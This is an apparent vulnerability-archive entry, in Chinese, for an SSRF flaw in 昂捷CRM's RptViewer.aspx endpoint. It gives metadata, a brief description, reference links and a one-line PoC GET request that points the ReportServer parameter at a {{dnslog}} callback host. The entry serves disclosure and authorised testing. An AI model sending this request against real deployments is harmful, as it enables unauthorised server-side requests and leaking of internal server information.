---
title: 昂捷CRM RptViewer.aspx存在SSRF漏洞
cve: ''
severity: 中危
type: SSRF
vendor: ''
product: 昂捷CRM
published: '2025-07-31'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-9831.html
biupoc_url: https://poc.biu.life/ti/buWiVWb_8y78nbzrMXm4sWz0aub8G2g2a4Hf4zDO-3i-S8f6NCTLgaPdo4fMZV6G-qljZYiwYoiJsgFIVwXgXEBrkw
references:
- https://www.ddpoc.com/DVB-2025-9831.html
- https://www.gm7.org/archives/32778
- https://www.mhtsec.com/807/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
---

# 昂捷CRM RptViewer.aspx存在SSRF漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/buWiVWb_8y78nbzrMXm4sWz0aub8G2g2a4Hf4zDO-3i-S8f6NCTLgaPdo4fMZV6G-qljZYiwYoiJsgFIVwXgXEBrkw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SSRF
- **影响产品**：昂捷CRM
- **收录日期**：2025-07-31
- **PoC 状态**：Public

## 描述

昂捷CRM RptViewer.aspx存在SSRF漏洞，攻击者可以利用该漏洞获取服务器敏感信息。

## PoC

```http
GET /WebForms/RptViewer.aspx?ReportServer=http://{{dnslog}}
```

独立文件：[`pocs/2025/2025_昂捷crm-rptviewer-aspx存在ssrf漏洞.http`](../../pocs/2025/2025_昂捷crm-rptviewer-aspx存在ssrf漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2025-9831.html
- https://www.gm7.org/archives/32778
- https://www.mhtsec.com/807/
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
